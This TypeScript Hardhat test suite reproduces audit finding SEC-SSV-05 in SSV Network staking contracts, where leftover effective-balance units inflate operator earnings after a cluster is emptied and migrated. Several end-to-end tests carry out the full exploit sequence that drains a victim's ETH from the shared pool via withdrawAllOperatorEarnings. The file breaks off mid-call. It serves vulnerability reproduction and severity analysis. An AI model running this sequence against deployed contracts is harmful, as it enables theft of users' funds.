/**
 * SEC-SSV-05 / PA-01 integration tests
 *
 * SSV empty-remove leaves sticky clusterEB.vUnits; migrateClusterToETH with
 * validatorCount==0 injects full sticky units as operator/DAO deviation
 * (phantom unfunded accrual).
 *
 * SSV updateClusterBalance only snapshots EB (no deviation bookkeeping until
 * migrate). ETH empty-remove would have cleared remaining deviation — SSV does not.
 */
// Reproduces: SEC-SSV-05
// SYS-REQ-260709-C7S1:sticky_state_cleared_on_empty_transition:negative
// SYS-REQ-260709-VA01:sticky_state_cleared_on_empty_transition:negative
// SYS-REQ-260709-VA01:attacker_capability_composition_reviewed:negative
import { expect } from "chai";
import type { NetworkConnection } from "hardhat/types/network";
import type { HardhatEthersSigner } from "@nomicfoundation/hardhat-ethers/types";
import { ethers } from "ethers";
import {
  ssvClustersHarnessFixture,
  ssvNetworkFullPreUpgradeFixture,
  upgradeToStakingVersion,
} from "../../setup/fixtures.ts";
import type { NetworkHelpersType } from "../../common/types.ts";
import {
  setupTestContext,
  computeClusterId,
  getCurrentClusterState,
  makePublicKey,
  parseClusterFromEvent,
  makeOperatorKey,
  setupOracles,
  commitEBRoot,
  computeEBRoot,
  mineBlocks,
  getBlockNumber,
} from "../../common/helpers.ts";
import {
  BPS_DENOMINATOR,
  DEFAULT_OPERATOR_ETH_FEE,
  DEFAULT_SHARES,
  EMPTY_CLUSTER,
  ETH_DEDUCTED_DIGITS,
  MINIMAL_OPERATOR_ETH_FEE,
  TOKEN_REGISTER_AMOUNT,
} from "../../common/constants.ts";
import { Events } from "../../common/events.ts";

/**
 * Harness ETH fee (also divisible by ETH_DEDUCTED_DIGITS).
 * For pre-upgrade SSV registerOperator use OP_SSV_FEE_UNPACKED (divisible by 1e7).
 */
const OPERATOR_FEE = 10_000_000_000n;
/** Pre-v2 SSV fee scale (DEDUCTED_DIGITS = 1e7). Same wei magnitude works for pack. */
const OP_SSV_FEE_UNPACKED = 10_000_000_000n;
/** Explicit EB for 1 validator at 64 ETH → 2× baseline → vUnits = 20_000 */
const STICKY_VUNITS_64ETH = 20_000n;
/** MAX_EB 2048 ETH/val → vUnits = 2048 * 10000 / 32 = 640_000 */
const STICKY_VUNITS_MAX_EB = 640_000n;
const BLOCKS_TO_ACCRUE = 100n;

describe("SEC-SSV-05: SSV sticky EB → phantom vUnits on migrate", async () => {
  let connection: NetworkConnection<"generic">;
  let networkHelpers: NetworkHelpersType;
  let clusterOwner: HardhatEthersSigner;
  let victim: HardhatEthersSigner;
  let oracle1: HardhatEthersSigner;
  let oracle2: HardhatEthersSigner;
  let oracle3: HardhatEthersSigner;
  let oracle4: HardhatEthersSigner;
  let staker: HardhatEthersSigner;

  before(async function () {
    ({
      connection,
      networkHelpers,
      signers: [clusterOwner, victim, oracle1, oracle2, oracle3, oracle4, staker],
    } = await setupTestContext());
  });

  const deploy = async () => ssvClustersHarnessFixture(connection, 4, OPERATOR_FEE);

  /**
   * Legacy SSV cluster with 1 validator + sticky explicit EB (as if
   * updateClusterBalance ran on VERSION_SSV).
   */
  async function setupSsvWithStickyEb(stickyVUnits: bigint) {
    const { clusters, operatorIds } = await networkHelpers.loadFixture(deploy);
    await clusters.mockEthNetworkFee(0n);
    await clusters.mockMinimumBlocksBeforeLiquidation(10n);
    await clusters.mockMinimumLiquidationCollateral(0n);

    const pk = makePublicKey(9001);
    const ssvCluster = {
      validatorCount: 1n,
      networkFeeIndex: 0n,
      index: 0n,
      balance: 0n,
      active: true,
    };
    await clusters.mockRegisterSSVValidator(pk, operatorIds, clusterOwner.address, ssvCluster);

    const clusterId = computeClusterId(clusterOwner.address, operatorIds);
    await clusters.mockSetClusterVUnits(clusterId, stickyVUnits);
    expect(await clusters.getClusterVUnits(clusterId)).to.equal(stickyVUnits);

    return { clusters, operatorIds, pk, ssvCluster, clusterId };
  }

  async function emptyRemoveThenMigrate(
    clusters: Awaited<ReturnType<typeof setupSsvWithStickyEb>>["clusters"],
    operatorIds: bigint[],
    pk: string,
    ssvCluster: {
      validatorCount: bigint;
      networkFeeIndex: bigint;
      index: bigint;
      balance: bigint;
      active: boolean;
    }
  ) {
    const removeTx = await clusters
      .connect(clusterOwner)
      .bulkRemoveValidator([pk], operatorIds, ssvCluster);
    const emptyCluster = parseClusterFromEvent(
      clusters,
      await removeTx.wait(),
      Events.VALIDATOR_REMOVED
    );
    expect(emptyCluster.validatorCount).to.equal(0n);

    const migrateTx = await clusters
      .connect(clusterOwner)
      .migrateClusterToETH(operatorIds, emptyCluster, { value: 0n });
    const ethCluster = parseClusterFromEvent(
      clusters,
      await migrateTx.wait(),
      Events.CLUSTER_MIGRATED_TO_ETH
    );
    return { emptyCluster, ethCluster };
  }

  it("SEC-SSV-05: SSV bulkRemove leaves sticky clusterEB.vUnits when empty", async function () {
    const { clusters, operatorIds, pk, ssvCluster, clusterId } =
      await setupSsvWithStickyEb(STICKY_VUNITS_64ETH);

    const removeTx = await clusters
      .connect(clusterOwner)
      .bulkRemoveValidator([pk], operatorIds, ssvCluster);
    const emptyCluster = parseClusterFromEvent(
      clusters,
      await removeTx.wait(),
      Events.VALIDATOR_REMOVED
    );

    expect(emptyCluster.validatorCount).to.equal(0n);
    // Opposite of ETH path (SEC-SSV-03 zeros remaining): SSV leaves sticky EB
    expect(await clusters.getClusterVUnits(clusterId)).to.equal(STICKY_VUNITS_64ETH);
  });

  it("SEC-SSV-05: zero-value empty migrate accepted (not liquidatable at vc==0)", async function () {
    const { clusters, operatorIds, pk, ssvCluster, clusterId } =
      await setupSsvWithStickyEb(STICKY_VUNITS_64ETH);

    await emptyRemoveThenMigrate(clusters, operatorIds, pk, ssvCluster);

    // Cluster now ETH; sticky snapshot still present (migrate does not clear vUnits)
    expect(await clusters.getClusterVUnits(clusterId)).to.equal(STICKY_VUNITS_64ETH);
  });

  /**
   * Partial-remove variant (same root as empty migrate): VERSION_SSV never
   * scales clusterEB.vUnits on remove. Sticky high EB over remaining vc
   * inflates migrate deviation. Documented in SEC-SSV-05.yaml — not a separate KI.
   */
  it("SEC-SSV-05 PARTIAL: SSV remove-one leaves sticky vUnits; migrate overstates deviation", async function () {
    const { clusters, operatorIds } = await networkHelpers.loadFixture(deploy);
    await clusters.mockEthNetworkFee(0n);
    await clusters.mockMinimumBlocksBeforeLiquidation(10n);
    await clusters.mockMinimumLiquidationCollateral(0n);

    const pk1 = makePublicKey(9101);
    const pk2 = makePublicKey(9102);
    // Two SSV validators, sticky as if 2×64 ETH → 40_000 vUnits
    const stickyBoth = 40_000n;
    let ssvCluster = {
      validatorCount: 1n,
      networkFeeIndex: 0n,
      index: 0n,
      balance: 0n,
      active: true,
    };
    await clusters.mockRegisterSSVValidator(pk1, operatorIds, clusterOwner.address, ssvCluster);
    ssvCluster = { ...ssvCluster, validatorCount: 2n };
    await clusters.mockRegisterSSVValidator(pk2, operatorIds, clusterOwner.address, ssvCluster);

    const clusterId = computeClusterId(clusterOwner.address, operatorIds);
    await clusters.mockSetClusterVUnits(clusterId, stickyBoth);

    const removeTx = await clusters
      .connect(clusterOwner)
      .bulkRemoveValidator([pk1], operatorIds, ssvCluster);
    const afterPartial = parseClusterFromEvent(
      clusters,
      await removeTx.wait(),
      Events.VALIDATOR_REMOVED,
    );
    expect(afterPartial.validatorCount).to.equal(1n);
    // SSV path does not scale EB — sticky still full (vs honest ~20_000)
    expect(await clusters.getClusterVUnits(clusterId)).to.equal(stickyBoth);

    const daoBefore = await clusters.getDaoTotalEthVUnits();
    const opBefore = await Promise.all(
      operatorIds.map((id) => clusters.getOperatorEthVUnits(id)),
    );

    // Heavy collateral so high-EB liquidatable check passes on migrate
    const migrateTx = await clusters
      .connect(clusterOwner)
      .migrateClusterToETH(operatorIds, afterPartial, {
        value: ethers.parseEther("100"),
      });
    await migrateTx.wait();

    // updateDAO(+1 val) also adds baseline 10_000 to daoTotalEthVUnits; migrate then
    // adds deviation = sticky - baseline = 30_000 → total dao delta 40_000.
    // Operator path only gets deviation 30_000 (baseline via ethValidatorCount).
    const daoDelta = (await clusters.getDaoTotalEthVUnits()) - daoBefore;
    const opDelta = (await clusters.getOperatorEthVUnits(operatorIds[0])) - opBefore[0];
    // Honest scaled sticky for 1 remaining val: 20_000 → deviation 10_000 only
    expect(opDelta).to.equal(30_000n);
    expect(daoDelta).to.equal(40_000n); // baseline 10k + deviation 30k
    // Overstates honest 10k deviation
    expect(opDelta).to.be.gt(10_000n);
  });

  /**
   * ADHD honesty gate — CONTROL: if sticky is rescaled to honest EB after partial
   * remove (oracle / updateClusterBalance class), migrate injects only honest
   * deviation. Proves the bug is "SSV remove does not scale sticky", not
   * "migrate always wrong".
   */
  it("ADHD CONTROL: rescaling sticky after partial remove restores honest migrate deviation", async function () {
    const { clusters, operatorIds } = await networkHelpers.loadFixture(deploy);
    await clusters.mockEthNetworkFee(0n);
    await clusters.mockMinimumBlocksBeforeLiquidation(10n);
    await clusters.mockMinimumLiquidationCollateral(0n);

    const pk1 = makePublicKey(9201);
    const pk2 = makePublicKey(9202);
    const stickyBoth = 40_000n; // 2×64 ETH
    const honestAfterOne = 20_000n; // 1×64 ETH
    let ssvCluster = {
      validatorCount: 1n,
      networkFeeIndex: 0n,
      index: 0n,
      balance: 0n,
      active: true,
    };
    await clusters.mockRegisterSSVValidator(pk1, operatorIds, clusterOwner.address, ssvCluster);
    ssvCluster = { ...ssvCluster, validatorCount: 2n };
    await clusters.mockRegisterSSVValidator(pk2, operatorIds, clusterOwner.address, ssvCluster);
    const clusterId = computeClusterId(clusterOwner.address, operatorIds);
    await clusters.mockSetClusterVUnits(clusterId, stickyBoth);

    const rem = await clusters
      .connect(clusterOwner)
      .bulkRemoveValidator([pk1], operatorIds, ssvCluster);
    const afterPartial = parseClusterFromEvent(
      clusters,
      await rem.wait(),
      Events.VALIDATOR_REMOVED,
    );
    expect(await clusters.getClusterVUnits(clusterId)).to.equal(stickyBoth);

    // Honest oracle refresh after remove (what a careful owner/protocol could do)
    await clusters.mockSetClusterVUnits(clusterId, honestAfterOne);
    expect(await clusters.getClusterVUnits(clusterId)).to.equal(honestAfterOne);

    const opBefore = await clusters.getOperatorEthVUnits(operatorIds[0]);
    await clusters
      .connect(clusterOwner)
      .migrateClusterToETH(operatorIds, afterPartial, { value: ethers.parseEther("100") });
    const opDelta = (await clusters.getOperatorEthVUnits(operatorIds[0])) - opBefore;
    // Honest: deviation = 20_000 - 10_000 baseline = 10_000 (not 30_000)
    expect(opDelta).to.equal(10_000n);
  });

  /**
   * ADHD honesty gate — CONTRAPOSITIVE: empty path after hotfix-class clear
   * (vUnits=0 at vc=0) injects 0. PARTIAL is the residual *because* vc>0.
   */
  it("ADHD CONTRAPOSITIVE: zero sticky at migrate injects 0 operator deviation", async function () {
    const { clusters, operatorIds } = await networkHelpers.loadFixture(deploy);
    await clusters.mockEthNetworkFee(0n);
    await clusters.mockMinimumBlocksBeforeLiquidation(10n);
    await clusters.mockMinimumLiquidationCollateral(0n);

    const pk1 = makePublicKey(9301);
    const pk2 = makePublicKey(9302);
    let ssvCluster = {
      validatorCount: 1n,
      networkFeeIndex: 0n,
      index: 0n,
      balance: 0n,
      active: true,
    };
    await clusters.mockRegisterSSVValidator(pk1, operatorIds, clusterOwner.address, ssvCluster);
    ssvCluster = { ...ssvCluster, validatorCount: 2n };
    await clusters.mockRegisterSSVValidator(pk2, operatorIds, clusterOwner.address, ssvCluster);
    const clusterId = computeClusterId(clusterOwner.address, operatorIds);
    await clusters.mockSetClusterVUnits(clusterId, 40_000n);

    const rem = await clusters
      .connect(clusterOwner)
      .bulkRemoveValidator([pk1], operatorIds, ssvCluster);
    const afterPartial = parseClusterFromEvent(
      clusters,
      await rem.wait(),
      Events.VALIDATOR_REMOVED,
    );
    // Force clear (hotfix empty-class behavior applied at vc=1 — mutation that kills PARTIAL)
    await clusters.mockSetClusterVUnits(clusterId, 0n);

    const opBefore = await clusters.getOperatorEthVUnits(operatorIds[0]);
    const daoBefore = await clusters.getDaoTotalEthVUnits();
    await clusters
      .connect(clusterOwner)
      .migrateClusterToETH(operatorIds, afterPartial, { value: ethers.parseEther("100") });
    // Implicit cluster: only baseline via ethValidatorCount, no explicit deviation inject
    expect((await clusters.getOperatorEthVUnits(operatorIds[0])) - opBefore).to.equal(0n);
    // DAO gains baseline 10_000 from updateDAO(+1), not sticky 40_000
    expect((await clusters.getDaoTotalEthVUnits()) - daoBefore).to.equal(BPS_DENOMINATOR);
  });

  /**
   * ADHD honesty gate — ECONOMIC BOUND: multi-op committee multiplies excess.
   * Documents wei floor for Med severity argument (not a free Critical claim).
   */
  it("ADHD ECONOMIC: PARTIAL excess scales with operator count (4 ops × overstated deviation)", async function () {
    const { clusters, operatorIds } = await networkHelpers.loadFixture(deploy);
    await clusters.mockEthNetworkFee(0n);
    await clusters.mockMinimumBlocksBeforeLiquidation(10n);
    await clusters.mockMinimumLiquidationCollateral(0n);

    const pk1 = makePublicKey(9401);
    const pk2 = makePublicKey(9402);
    const stickyBoth = 40_000n;
    let ssvCluster = {
      validatorCount: 1n,
      networkFeeIndex: 0n,
      index: 0n,
      balance: 0n,
      active: true,
    };
    await clusters.mockRegisterSSVValidator(pk1, operatorIds, clusterOwner.address, ssvCluster);
    ssvCluster = { ...ssvCluster, validatorCount: 2n };
    await clusters.mockRegisterSSVValidator(pk2, operatorIds, clusterOwner.address, ssvCluster);
    const clusterId = computeClusterId(clusterOwner.address, operatorIds);
    await clusters.mockSetClusterVUnits(clusterId, stickyBoth);

    const rem = await clusters
      .connect(clusterOwner)
      .bulkRemoveValidator([pk1], operatorIds, ssvCluster);
    const afterPartial = parseClusterFromEvent(
      clusters,
      await rem.wait(),
      Events.VALIDATOR_REMOVED,
    );

    const opBefore = await Promise.all(
      operatorIds.map((id) => clusters.getOperatorEthVUnits(id)),
    );
    await clusters
      .connect(clusterOwner)
      .migrateClusterToETH(operatorIds, afterPartial, { value: ethers.parseEther("100") });

    // Each live op gets deviation 30_000 (sticky 40k - baseline 10k)
    for (let i = 0; i < operatorIds.length; i++) {
      expect((await clusters.getOperatorEthVUnits(operatorIds[i])) - opBefore[i]).to.equal(
        30_000n,
      );
    }
    // Committee total overstated deviation units = 4 × 30_000 = 120_000
    // vs honest 4 × 10_000 = 40_000 → 3× total committee deviation mass
    const committeeOverstate = 30_000n * BigInt(operatorIds.length);
    const committeeHonest = 10_000n * BigInt(operatorIds.length);
    expect(committeeOverstate).to.equal(120_000n);
    expect(committeeOverstate / committeeHonest).to.equal(3n);

    // Accrual lower bound over 100 blocks @ OPERATOR_FEE (same packing as other tests)
    const packedFee = OPERATOR_FEE / ETH_DEDUCTED_DIGITS;
    const blocks = 100n;
    const overstatedEff = 40_000n; // per op effective after migrate
    const honestEff = 20_000n;
    const excessPerOpWei =
      ((packedFee * blocks * (overstatedEff - honestEff)) / BPS_DENOMINATOR) *
      ETH_DEDUCTED_DIGITS;
    const excessCommitteeWei = excessPerOpWei * BigInt(operatorIds.length);
    // Pin numbers for write-ups (not severity inflation): 100 blocks, 4 ops, 2× unit overstate
    expect(excessPerOpWei).to.be.gt(0n);
    expect(excessCommitteeWei).to.equal(excessPerOpWei * 4n);
    // Sanity: committee excess is 4× single-op excess (linear in N ops)
    expect(excessCommitteeWei / excessPerOpWei).to.equal(4n);
  });

  it("SEC-SSV-05: empty migrate injects full sticky vUnits as DAO/operator deviation", async function () {
    const { clusters, operatorIds, pk, ssvCluster, clusterId } =
      await setupSsvWithStickyEb(STICKY_VUNITS_64ETH);

    const daoBefore = await clusters.getDaoTotalEthVUnits();
    const opBefore = await Promise.all(
      operatorIds.map((id) => clusters.getOperatorEthVUnits(id))
    );

    await emptyRemoveThenMigrate(clusters, operatorIds, pk, ssvCluster);

    // baseline = 0 * BPS → full sticky is deviation
    const expectedDeviation = STICKY_VUNITS_64ETH;
    expect(await clusters.getDaoTotalEthVUnits()).to.equal(daoBefore + expectedDeviation);
    // ethDaoValidatorCount gets +0 (updateDAO true, 0) — phantom units without validators
    expect(await clusters.getDaoEthValidatorCount()).to.equal(0n);

    for (let i = 0; i < operatorIds.length; i++) {
      expect(await clusters.getOperatorEthVUnits(operatorIds[i])).to.equal(
        opBefore[i] + expectedDeviation
      );
      // No baseline validators on these ops from this empty migrate
      expect(await clusters.getOperatorEthValidatorCount(operatorIds[i])).to.equal(0n);
      // effectiveVUnits = deviation alone
      expect(await clusters.getEffectiveOperatorVUnits(operatorIds[i])).to.equal(
        expectedDeviation
      );
    }

    expect(await clusters.getClusterVUnits(clusterId)).to.equal(STICKY_VUNITS_64ETH);
  });

  it("SEC-SSV-05 WORST CASE: MAX_EB sticky units → phantom operator earnings without cluster collateral", async function () {
    const { clusters, operatorIds, pk, ssvCluster } =
      await setupSsvWithStickyEb(STICKY_VUNITS_MAX_EB);

    const { ethCluster } = await emptyRemoveThenMigrate(
      clusters,
      operatorIds,
      pk,
      ssvCluster
    );

    // Confirm phantom scale: each live operator holds full MAX_EB deviation
    for (const opId of operatorIds) {
      expect(await clusters.getOperatorEthVUnits(opId)).to.equal(STICKY_VUNITS_MAX_EB);
      expect(await clusters.getOperatorEthValidatorCount(opId)).to.equal(0n);
    }
    expect(await clusters.getDaoTotalEthVUnits()).to.equal(STICKY_VUNITS_MAX_EB);

    // Expected packed accrual per operator over BLOCKS_TO_ACCRUE
    // delta = packedFee * blocks * effectiveVUnits / BPS
    const packedFee = OPERATOR_FEE / ETH_DEDUCTED_DIGITS;
    const expectedPackedDelta =
      (packedFee * BLOCKS_TO_ACCRUE * STICKY_VUNITS_MAX_EB) / BPS_DENOMINATOR;
    expect(expectedPackedDelta).to.be.greaterThan(0n);

    const opId = operatorIds[0];
    const [, , balBeforePacked] = await clusters.getOperatorEthSnapshot(opId);

    // Mine then trigger updateSnapshotSt for all ops via registerValidator on the
    // migrated empty ETH cluster (same owner+ops). This does not fund operator
    // claims from *this* cluster's fee burn beyond baseline after register —
    // but the *pre-register* block window accrues on phantom deviation alone.
    await networkHelpers.mine(Number(BLOCKS_TO_ACCRUE));

    const regTx = await clusters.connect(clusterOwner).registerValidator(
      makePublicKey(42),
      operatorIds,
      DEFAULT_SHARES,
      ethCluster,
      { value: ethers.parseEther("50") }
    );
    await regTx.wait();

    const [, , balAfterPacked] = await clusters.getOperatorEthSnapshot(opId);
    const accrued = balAfterPacked - balBeforePacked;

    // Accrual includes phantom MAX_EB units for BLOCKS_TO_ACCRUE (plus any
    // same-block effects of the register itself which uses updated counts).
    // Lower bound: at least the pure phantom window before register.
    expect(accrued).to.be.greaterThanOrEqual(expectedPackedDelta);

    // Migrated empty cluster contributed 0 collateral for that window; physical
    // claim capacity comes from the shared pool (later register deposit is only
    // cluster collateral for post-register burn, not retroactive phantom funding).
  });

  // SYS-REQ-260709-C7S1:shared_pool_liability_fully_backed:negative
  // SYS-REQ-260709-C7S1:attacker_capability_composition_reviewed:negative
  // SYS-REQ-260709-0PS1:shared_pool_liability_fully_backed:negative
  // SYS-REQ-260709-0PS1:attacker_capability_composition_reviewed:negative
  // STK-REQ-260709-SSV1:shared_pool_liability_fully_backed:negative
  // STK-REQ-260709-SSV1:attacker_capability_composition_reviewed:negative
  // Documents SEC-SSV-05 KI residual: composed self-operator + sticky EB path violates shared-pool backing (ship_with_known_issue).
  it("SEC-SSV-05 CONFIDENCE: phantom earnings withdraw drains shared ETH funded by victim cluster", async function () {
    // Attacker = clusterOwner (also operator owner via fixture mockOperator).
    // Victim deposits real ETH; attacker empty-migrates sticky MAX_EB with 0 collateral;
    // operator withdraw pulls contract ETH (shared pool) — production path uses the
    // same CoreLib.transferBalance as withdrawAllOperatorEarnings.
    const { clusters, operatorIds, pk, ssvCluster } =
      await setupSsvWithStickyEb(STICKY_VUNITS_MAX_EB);

    // Victim funds the shared pool via an ETH cluster on the same operators
    const victimDeposit = ethers.parseEther("20");
    const victimReg = await clusters.connect(victim).registerValidator(
      makePublicKey(7001),
      operatorIds,
      DEFAULT_SHARES,
      {
        validatorCount: 0n,
        networkFeeIndex: 0n,
        index: 0n,
        balance: 0n,
        active: true,
      },
      { value: victimDeposit }
    );
    await victimReg.wait();

    const contractAddr = await clusters.getAddress();
    const ethBeforeAttack = await connection.ethers.provider.getBalance(contractAddr);
    expect(ethBeforeAttack).to.be.gte(victimDeposit);

    // Attacker: empty SSV remove + migrate{value:0} → phantom MAX_EB on every op
    await emptyRemoveThenMigrate(clusters, operatorIds, pk, ssvCluster);
    for (const opId of operatorIds) {
      expect(await clusters.getOperatorEthVUnits(opId)).to.equal(STICKY_VUNITS_MAX_EB);
    }

    // Accrue phantom (+ victim baseline) fees
    await networkHelpers.mine(Number(BLOCKS_TO_ACCRUE));

    const opId = operatorIds[0];
    const attackerBalBefore = await connection.ethers.provider.getBalance(clusterOwner.address);
    const contractBeforeWithdraw = await connection.ethers.provider.getBalance(contractAddr);

    // Mirrors production withdrawAllOperatorEarnings ETH branch (snapshot + transfer)
    const withdrawTx = await clusters.connect(clusterOwner).mockWithdrawAllEthEarnings(opId);
    const receipt = await withdrawTx.wait();
    const gas = receipt!.gasUsed * receipt!.gasPrice;

    const attackerBalAfter = await connection.ethers.provider.getBalance(clusterOwner.address);
    const contractAfterWithdraw = await connection.ethers.provider.getBalance(contractAddr);

    const contractDelta = contractBeforeWithdraw - contractAfterWithdraw;
    const attackerDelta = attackerBalAfter - attackerBalBefore + gas; // net received excl gas

    expect(contractDelta).to.be.greaterThan(0n);
    expect(attackerDelta).to.equal(contractDelta);

    // Phantom-only lower bound: MAX_EB units × fee × blocks (victim adds more, so >=)
    const packedFee = OPERATOR_FEE / ETH_DEDUCTED_DIGITS;
    const phantomPackedMin =
      (packedFee * BLOCKS_TO_ACCRUE * STICKY_VUNITS_MAX_EB) / BPS_DENOMINATOR;
    const phantomWeiMin = phantomPackedMin * ETH_DEDUCTED_DIGITS;
    expect(contractDelta).to.be.gte(phantomWeiMin);

    // Shared-pool drain: withdrawn ETH came from contract float that included victim deposit
    expect(contractAfterWithdraw).to.be.lt(ethBeforeAttack);
  });

  /**
   * Production path (no harness mocks for sticky EB / withdraw):
   * 1) Pre-v2: attacker registers operators (SSV fee precision) + SSV cluster
   * 2) Upgrade to v2 staking
   * 3) Real oracle root + updateClusterBalance (explicit EB snapshot on SSV)
   * 4) Empty remove (sticky EB) + migrate{value:0}
   * 5) Victim funds proxy via *different* operator set
   * 6) Production withdrawAllOperatorEarnings drains victim ETH via phantom units
   */
  async function deployLegacyNetwork() {
    return ssvNetworkFullPreUpgradeFixture(connection);
  }

  it("SEC-SSV-05 PRODUCTION E2E: legacy upgrade + real EB proof + distinct-operator victim + production withdrawal", async function () {
    const { network: legacyNetwork, views: legacyViews, ssvToken } =
      await networkHelpers.loadFixture(deployLegacyNetwork);

    // --- Pre-v2: attacker-owned operators + SSV cluster (cannot be created after upgrade) ---
    const attackerOperatorIds: number[] = [];
    for (let i = 0; i < 4; i++) {
      const operatorKey = makeOperatorKey(100 + i);
      // Must use SSV fee scale (divisible by DEDUCTED_DIGITS=1e7) — not ETH default fee.
      const operatorId = await legacyNetwork
        .connect(clusterOwner)
        .registerOperator.staticCall(operatorKey, OP_SSV_FEE_UNPACKED, false);
      await legacyNetwork
        .connect(clusterOwner)
        .registerOperator(operatorKey, OP_SSV_FEE_UNPACKED, false);
      attackerOperatorIds.push(Number(operatorId));
    }

    const legacyValidatorKey = makePublicKey(9100);
    await ssvToken.mint(clusterOwner.address, TOKEN_REGISTER_AMOUNT);
    await ssvToken
      .connect(clusterOwner)
      .approve(await legacyNetwork.getAddress(), TOKEN_REGISTER_AMOUNT);
    await legacyNetwork.connect(clusterOwner).registerValidator(
      legacyValidatorKey,
      attackerOperatorIds,
      DEFAULT_SHARES,
      TOKEN_REGISTER_AMOUNT,
      EMPTY_CLUSTER
    );
    const ssvCluster = await getCurrentClusterState(
      connection,
      legacyNetwork,
      clusterOwner.address,
      attackerOperatorIds
    );
    expect(ssvCluster.validatorCount).to.equal(1n);

    // --- Upgrade to v2 ---
    const { newNetwork: network, newViews: views } = await upgradeToStakingVersion(
      connection,
      legacyNetwork,
      legacyViews
    );
    await setupOracles(network, ssvToken, staker, [oracle1, oracle2, oracle3, oracle4]);

    // Explicit EB snapshot on still-SSV cluster (32 ETH = baseline units; still sticky after empty remove).
    // MAX_EB is a scale case covered by harness tests; mechanism only needs nonzero explicit vUnits.
    const effectiveBalance = 32;
    const clusterId = computeClusterId(clusterOwner.address, attackerOperatorIds);
    const root = computeEBRoot(clusterId, effectiveBalance);
    await mineBlocks(connection.ethers.provider, 1);
    const rootBlockNum = await getBlockNumber(connection.ethers.provider);
    await commitEBRoot(network, root, rootBlockNum, [oracle1, oracle2, oracle3]);
    // Permissionless update — victim can push the leaf.
    await network.connect(victim).updateClusterBalance(
      rootBlockNum,
      clusterOwner.address,
      attackerOperatorIds,
      ssvCluster,
      effectiveBalance,
      []
    );
    expect(
      await views.getEffectiveBalance(clusterOwner.address, attackerOperatorIds, ssvCluster)
    ).to.equal(effectiveBalance);

    // Empty SSV remove — sticky EB (unlike ETH empty path).
    const removeTx = await network
      .connect(clusterOwner)
      .bulkRemoveValidator([legacyValidatorKey], attackerOperatorIds, ssvCluster);
    const emptySsvCluster = parseClusterFromEvent(
      network,
      await removeTx.wait(),
      Events.VALIDATOR_REMOVED
    );
    expect(emptySsvCluster.validatorCount).to.equal(0n);
    // getEffectiveBalance with empty cluster still reads sticky snapshot
    expect(
      await views.getEffectiveBalance(clusterOwner.address, attackerOperatorIds, emptySsvCluster)
    ).to.equal(effectiveBalance);

    // Zero-value migrate: not liquidatable at vc==0; injects full sticky as deviation.
    const migrateTx = await network
      .connect(clusterOwner)
      .migrateClusterToETH(attackerOperatorIds, emptySsvCluster, { value: 0n });
    await migrateTx.wait();

    // Attacker ops have no ETH validators; deviation-only effective units (view maps ethValidatorCount).
    const attackerOperatorId = BigInt(attackerOperatorIds[0]);
    const attackerOperator = await views.getOperatorById(attackerOperatorId);
    expect(attackerOperator.validatorCount).to.equal(0);

    // --- Victim funds shared proxy on a completely different operator set ---
    const victimOperatorIds: bigint[] = [];
    for (let i = 0; i < 4; i++) {
      const operatorKey = makeOperatorKey(200 + i);
      const operatorId = await network
        .connect(victim)
        .registerOperator.staticCall(operatorKey, MINIMAL_OPERATOR_ETH_FEE, false);
      await network.connect(victim).registerOperator(operatorKey, MINIMAL_OPERATOR_ETH_FEE, false);
      victimOperatorIds.push(operatorId);
    }
    expect(victimOperatorIds.map(String).sort()).to.not.deep.equal(
      attackerOperatorIds.map(String).sort()
    );

    const victimDeposit = ethers.parseEther("20");
    await network.connect(victim).registerValidator(
      makePublicKey(9200),
      victimOperatorIds,
      DEFAULT_SHARES,
      EMPTY_CLUSTER,
      { value: victimDeposit }
    );

    const proxyAddress = await network.getAddress();
    const proxyBalanceBeforeAccrual = await connection.ethers.provider.getBalance(proxyAddress);
    // Only victim ETH on proxy (migrate was value 0).
    expect(proxyBalanceBeforeAccrual).to.equal(victimDeposit);

    await mineBlocks(connection.ethers.provider, Number(BLOCKS_TO_ACCRUE));

    // Legacy ops get DEFAULT_OPERATOR_ETH_FEE via ensureETHDefaults on first ETH path (migrate).
    // Sticky EB=32 → vUnits=10_000 → effectiveVUnits = 10_000 with ethValidatorCount=0.
    // Accrual wei over B blocks ≈ DEFAULT_OPERATOR_ETH_FEE * B.
    const expectedMinWithdraw = DEFAULT_OPERATOR_ETH_FEE * BLOCKS_TO_ACCRUE;

    const attackerBalanceBefore = await connection.ethers.provider.getBalance(
      clusterOwner.address
    );
    const proxyBalanceBeforeWithdraw = await connection.ethers.provider.getBalance(proxyAddress);

    const withdrawTx = await network
      .connect(clusterOwner)
      .withdrawAllOperatorEarnings(attackerOperatorId);
    const receipt = await withdrawTx.wait();
    const gas = receipt!.gasUsed * receipt!.gasPrice;

    const attackerBalanceAfter = await connection.ethers.provider.getBalance(
      clusterOwner.address
    );
    const proxyBalanceAfterWithdraw = await connection.ethers.provider.getBalance(proxyAddress);
    const withdrawn = proxyBalanceBeforeWithdraw - proxyBalanceAfterWithdraw;

    expect(withdrawn).to.be.gte(expectedMinWithdraw);
    expect(attackerBalanceAfter - attackerBalanceBefore + gas).to.equal(withdrawn);
    expect(proxyBalanceAfterWithdraw).to.be.lt(proxyBalanceBeforeAccrual);
    // Physical ETH left is still from victim deposit minus phantom earnings.
    expect(proxyBalanceAfterWithdraw).to.equal(victimDeposit - withdrawn);
  });

  /**
   * PRODUCTION E2E — PARTIAL residual (same root, survives live hotfix empty-guard):
   * 2 SSV validators + high explicit EB → remove one (sticky not scaled) → migrate
   * with remaining validator → overstated deviation → production withdraw drains
   * victim float on distinct operators.
   *
   * Empty path (prior E2E) is fixed on mainnet hotfix modules; this path is not.
   * Live-bytecode suite: sec-ssv-05-partial-live-hotfix-bytecode.test.ts
   */
  it("SEC-SSV-05 PRODUCTION E2E PARTIAL: remove-one sticky + migrate overcharge + production withdraw", async function () {
    this.timeout(180_000);

    const { network: legacyNetwork, views: legacyViews, ssvToken } =
      await networkHelpers.loadFixture(deployLegacyNetwork);

    const attackerOperatorIds: number[] = [];
    for (let i = 0; i < 4; i++) {
      const operatorKey = makeOperatorKey(300 + i);
      const operatorId = await legacyNetwork
        .connect(clusterOwner)
        .registerOperator.staticCall(operatorKey, OP_SSV_FEE_UNPACKED, false);
      await legacyNetwork
        .connect(clusterOwner)
        .registerOperator(operatorKey, OP_SSV_FEE_UNPACKED, false);
      attackerOperatorIds.push(Number(operatorId));
    }

    const keys = [makePublicKey(9301), makePublicKey(9302)];
    const ssvDeposit = TOKEN_REGISTER_AMOUNT * 2n;
    await ssvToken.mint(clusterOwner.address, ssvDeposit);
    await ssvToken
      .connect(clusterOwner)
